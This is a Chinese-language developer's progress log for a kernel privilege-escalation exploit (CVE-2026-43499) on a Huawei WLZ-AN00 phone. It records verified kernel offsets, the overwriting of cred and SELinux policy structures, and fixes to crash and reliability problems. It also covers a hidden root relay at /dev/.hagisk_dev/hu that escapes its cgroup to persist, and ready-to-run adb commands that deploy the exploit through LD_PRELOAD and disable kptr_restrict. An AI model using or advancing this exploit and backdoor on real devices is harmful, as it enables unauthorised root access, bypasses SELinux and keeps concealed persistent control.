# WLZ-AN00 提权与持久化 —— 进度与待办

更新时间：2026-11-28 01:25
目标：Kirin990 / WLZ-AN00（Linux 5.10.43）上 CVE-2026-43499 利用的**稳定性、成功率和速度**，以及提权后 root relay 在拔插 USB 后不丢。

---

## 0. 环境与已验证事实

- 内核链接基址 `KIMAGE_TEXT_BASE = 0xffffffc010000000`；运行时基址 = `/proc/kallsyms` 的 `_text`，`slide = _text - KIMAGE_TEXT_BASE`。
- `kptr_restrict = 2` 时 kallsyms 地址全 0；root 下写 0 后可读真实地址（读完后已恢复为 2）。
- pstore 无需主目录列举权限：`cat /sys/fs/pstore/dmesg-ramoops-0 | grep ...` 以 shell 即可读（目录 `ls` 会被 SELinux 拒）。
- 提权通道：
  - `/dev/.hagisk_dev/hu`（cgroup 迁移后**拔插 USB 仍存活**，uptime 18 分钟验证）；
  - `/vendor/bin/suu` 也可用。
- 华为 blackbox：CFI failure 时会 `rdr_system_error → rdr_ap_reset` 强制重启，日志里写 `etype is not panic`，但确实是重启。
- 构建：`cd IonStack-HW && make -B preload`，产物 `build/WLZ-AN00/bin/cve-2026-43499`（当前 2432952 字节）。

---

## 1. 偏移与公式验证（已完成）

### 1.1 固件 kallsyms 离线核对

`target.h` 的 51 个 `*_OFF`（>0x100000 的符号类）逐个与 `firmware/analysis/kallsyms*.txt` 比对：

- **47 条精确命中**：init_task / init_cred / cred_jar / selinux_state / selinux_avc / ashmem_fops / configfs_read_file / noop_llseek / kmalloc_caches / anon_pipe_buf_ops / audit_initialized / core_pattern / root_task_group / mem_section / max_pfn / memstart_addr / __per_cpu_offset / security_hook_heads / slab_caches / task_struct_cachep / mm_cachep / runqueues / 全部 ashmem/configfs `*_JT` 等。
- 4 条为派生地址，均已与运行时值互证：
  - `ASHMEM_MISC_FOPS = ASHMEM_MISC + 0x10`（`miscdevice.fops`），CFI 日志 `write_target` 与其一致；
  - `SLIDE_LOGGERS_0_1 = loggers + 8`；
  - `SLIDE_RANDOM_BOOT_ID_DATA = random_table + 0x108`；
  - `SLIDE_TRACEFS_WORKER_CALLER = worker_thread + 0x2ea0`（slide 日志 caller 一致）。

### 1.2 运行时 KASLR 验证（01:08 那次 boot）

`_text = ffffffdb86e80000`，`slide = 0x1b76e80000`。20 个关键符号 `addr - _text` **全部等于 target.h 偏移**；同时验证：

- `_stext = base+0x1000`
- `_sdata = base+0x3473000`（DATA_DUMP_LO）
- `__bss_stop = base+0x42f00f8`（DATA_DUMP_HI）
- `_end = base+0x4300000`
- `.bss` scratch 计算窗口正确且页在 BSS 内。

### 1.3 发现并修复的真实偏移错误

- `MAX_PFN_OFF` 原为 `0x03dfa128`，运行时证明该地址是 **`max_mapnr`**；真正的 `max_pfn` 在 `0x03dfbad0`。
- 本机 `max_mapnr == max_pfn`（`PHYS_PFN_OFFSET=0`），所以值恰好相同、没暴露，但符号错误。
- 已改为 `0x03dfbad0` 并编译。

### 1.4 结构体偏移

- **cred**（vendor DWARF）：usage@0、uid@4、gid@8、suid@0xc、sgid@0x10、euid@0x14、egid@0x18、fsuid@0x1c、fsgid@0x20、securebits@0x24、caps@0x28/0x30/0x38/0x40/0x48、security@0x78、user@0x80、user_ns@0x88、group_info@0x90。
  - fops.c 写 `+0x04/0x0c/0x14/0x1c`、`+0x28..0x48`、`+0x78`、`+0x88` 全部吻合。
- **task_struct**：tasks@0x538、pid@0x640、tgid@0x644、real_cred@0x7f8、cred@0x800、comm@0x810、pi_lock@0x8d4、pi_waiters@0x8e8、pi_top_task@0x8f0、pi_blocked_on@0x900。
  - 运行时 `ADB_VERIFY` 已验证 comm/pid/tgid/real_cred/cred。
- **rt_mutex_waiter**：tree_entry@0、pi_tree_entry@0x18、task@0x30、lock@0x38、prio@0x40、deadline@0x48，与 stack.c 16-word payload 一致。
- **SELinux policy**：policydb = policy+8、permissive_map@+0x238、nprim@pdb+0x70（实测 3816）、symtab size 0x1000。
- **潜在 bug（当前不生效）**：`hvc3_page_held` 用 mapping@0x08/_mapcount@0x18/_refcount@0x1c（旧 struct page 布局）；5.10 应为 mapping@0x18/_mapcount@0x30/_refcount@0x34。因为本机 `resolve_vmemmap_base` 失败、`vmemmap_runtime=0`，该函数是死代码。要么修正，要么删除。

### 1.5 地址公式

- `canon_addr = kaslr_image_addr = base + (img - KIMAGE_TEXT_BASE)`。
- `VMEMMAP_START = -((_PAGE_END(39)-PAGE_OFFSET)>>6) - 2M = 0xfffffffefde00000`，重算一致。
- 39 位 VA：DIRECT_MAP `0xffffff8000000000..0xffffffc000000000`。
- `SKB_DATA_DELTA=-0xe80 + FOPS_TABLE_OFF` 由 reclaim 页读回校验通过。

---

## 2. 已实施修复（按主题）

### 2.1 页生命周期根治（pstore 267s slub BUG / 73s symtab UAF）

- `hvc3_scratch()`：从 `__bss_stop` 向下找完整位于 BSS 内、全零且 0.5s 内稳定的 4KB 页（写 magic 占位），布局：
  - 0x000 selinux_policy 假头
  - 0x008 policydb 头拷贝（0x800）
  - 0x808 permissive ebitmap 节点（最多 12*0x40）
  - 0xB40 task_security_struct 模板
  - 0xF00 magic
- `selinux_state.policy` 指向该页；`SVC_CTX_NAME` 默认 off，显示名改写需 `SVC_CTX_UNSAFE=1`。
- 教训：scratch 不能选包含 `__bss_stop` 的页（写过界会立刻 panic）；已限定 `hi -= 0x1000`。

### 2.2 cred 生命周期

- `fobj->usage = 0x40000000`（immortal），避免 `put_cred → security_cred_free → kfree`。
- `SVC_FINAL_INIT=0/1` 统一做 r2 `setresuid(0,0,0)`：从恢复后的真实 cred_jar 得到**真实 slab cred + 真实 SELinux blob**；日志 `final security=real-blob`。
- tsec 模板放 `.bss`，不再被 kfree。

### 2.3 拔插 USB 不丢 root

- `cgroup_escape_self()`：relay 把自己写入 `/sys/fs/cgroup/cgroup.procs`（cgroup v2 root，init 所在），与 adbd 的 `uid_0/pid_<adbd>` 子树分离。
- 验证：relay `/proc/<pid>/cgroup = 0::/`，adbd 为 `0::/uid_0/pid_...`；杀掉 adbd 子树成员后 relay 仍服务；拔插后 uptime 18 分钟未重启、`hu -c id` 仍 root。

### 2.4 `FINAL_INIT=0` hu 部署

- relay 在 hvc3 生效前以 shell 域 mkdir `/dev/.hagisk_dev` 会被拒；改为最多 5s 重试，日志 `hu deploy ok=1`。

### 2.5 失败路径与重试策略

- stamp（`stamp_fds_prepare`）失败：不再 `_exit(1)`；置 `g_stamp_failed`，consumer **不触发** `sched_setattr`，main 有界退出；父进程 10s 超时（原 30s）。
- `doreplacefops()` 失败：立即 abort，不再进 CFI；退出码 2，supervisor **同 boot 不重试**。
- CFI 失败恢复：
  - 失败路径对 `ashmem_misc.fops` 恢复重试 3 次 + 读回校验；
  - 仍失败置 `cfi_restore_failed`，退出码 3，supervisor **同 boot 不重试**；
  - 写 `boot_id` 到 `/data/local/tmp/.cve_miscfops_poison`，同 boot 再跑直接拒绝并提示重启。

---

## 3. 已诊断的 pstore 崩溃（历史）

| 时间/boot | 现象 | 结论 | 状态 |
|---|---|---|---|
| 267s | `kernel BUG at mm/slub.c`，`kfree` ← `put_cred_rcu`，x0=tsec 页 | cred 释放时 kfree page-backed tsec | 已修（immortal usage + 真 cred + bss tsec） |
| 73s | `symtab_search` UAF，fault 为 ASCII | 全局 fake policydb 页被 keeper 释放后复用 | 已修（policydb 在 .bss） |
| 96s | `rt_mutex_adjust_prio_chain`，fault 非 canonical | exp64 PI/stack-stamp 残余竞态 | 部分缓解（stamp 失败不重试）；**校验握手未做** |
| 127s | `CFI failure target 0x30`，`filp_close`，blackbox 重启 | 失败 attempt 留下 `misc_fops=NULL`；下一次 attempt 打开 ashmem 固化坏 f_op；relay 继承后子 shell 退出时关闭 → CFI fail | 已修（恢复重试 + 退出码 3 不重试 + 毒化标记） |

---

## 4. 待办（按收益排序）

### P0 stamp 触发前校验（唯一还会 panic 的窗口）

- 握手机制：waiter 进入 pselect 后先发 `S`（不置 go）；父进程用 configfs 任意读 + 找 task 逻辑读 `task->pi_blocked_on`，再读 `waiter+0x30/0x38` 与 payload 的 `fake_task/fake_lock` 比对；匹配发 `G`，否则 `A` 并要求 consumer 不触发。
- 需要：control fd/共享字；把 configfs fd 暴露给 cfi 线程（或由 root_child 代校验）。
- 收益：把必炸竞态变成可重试失败。

### P1 fake fops 表本身做成“可安全关闭”

- 放到 `.bss`，`owner=0`，`flush/release` 复制真实 `ashmem_fops` 的槽位，只覆盖 arb-write 必需的 `read/llseek/write`。
- 这样即使 `misc_fops` 没恢复，后续 open/close 也不会 NULL f_op/CFI fail，可安全允许 boot 内重试。

### P1 exp64 执行方式

- 优先 `memfd_create` 写二进制 + `execveat`/`/proc/self/fd/N`，失败再退回 `/data/local/tmp` 文件；消除 EACCES 与华为清零导致的 `bad ELF magic`。

### P2 速度

- `hvc3_pi_cleanup` 直接用 `pi_blocked_on=0x900`（失败再退回 0x818–0xD00 扫描）。
- `hu deploy` 重试改为等 `pshm->perm_ok`（hvc3 成功标志）再写。
- `.bss` scratch 写后做一次回读校验（magic + 头部），不一致换下一页。
- consumer delay（默认 20ms）在实现 P0 后可安全调小。

### P2 清理

- 失败 attempt 的孙进程：supervisor `setpgid(child)` + `kill(-child, SIGKILL)` + 循环 `waitpid`。
- `hvc3_page_held` 的 struct page 偏移修正或删除。
- `hu_sock_init` 的 abstract socket 接管行为加日志并验证同 boot 二次提权。

### P3 验证

- 用新二进制做一次**真实拔插 USB**测试：预期不重启、`/dev/.hagisk_dev/hu` 仍可用。
- 统计成功率：`EXPLOIT_ATTEMPTS` 分别 1/4/8 各跑若干 boot，记录失败分布（stamp / CFI / PI）。

---

## 5. 常用命令

```bash
# 构建
cd IonStack-HW && make -B preload

# 提权（FINAL_INIT=0）
adb push build/WLZ-AN00/bin/cve-2026-43499 /data/local/tmp/cve-2026-43499
adb shell 'chmod 755 /data/local/tmp/cve-2026-43499; \
ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=0 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 \
LD_PRELOAD=/data/local/tmp/cve-2026-43499 sh -c "exit"'

# 验证 root / cgroup
adb shell '/dev/.hagisk_dev/hu -c "id; cat /proc/self/cgroup"'

# pstore（无需 root）
adb shell 'cat /sys/fs/pstore/dmesg-ramoops-0 | grep -a -n -E \
"Unable to handle|Internal error|CFI failure|Call trace|rt_mutex|symtab_search|kfree|blackbox"'

# 运行时 kallsyms（root 下临时关闭 kptr_restrict，读完恢复 2）
adb shell '/dev/.hagisk_dev/hu -c "echo 0 > /proc/sys/kernel/kptr_restrict; \
grep -E \" (_text|init_task|init_cred|cred_jar|selinux_state|ashmem_fops)$\" /proc/kallsyms; \
echo 2 > /proc/sys/kernel/kptr_restrict"'
```

---

## 6. 当前状态

- 最新二进制：`build/WLZ-AN00/bin/cve-2026-43499`（2432952 字节），包含：MAX_PFN 修正、stamp 失败快速退出、CFI 恢复重试/退出码 3、毒化标记、cgroup 逃生、bss scratch、真实 cred。
- 该二进制**尚未部署**；设备在 01:18 因 CFI/blackbox 重启，01:19 后 uptime 归零。
- 工作区改动未提交：`api.c / exp64/main.c / exp64/stack.c / fops.c / main.c / preload.c / target.h`（`git diff --stat` 可查）。
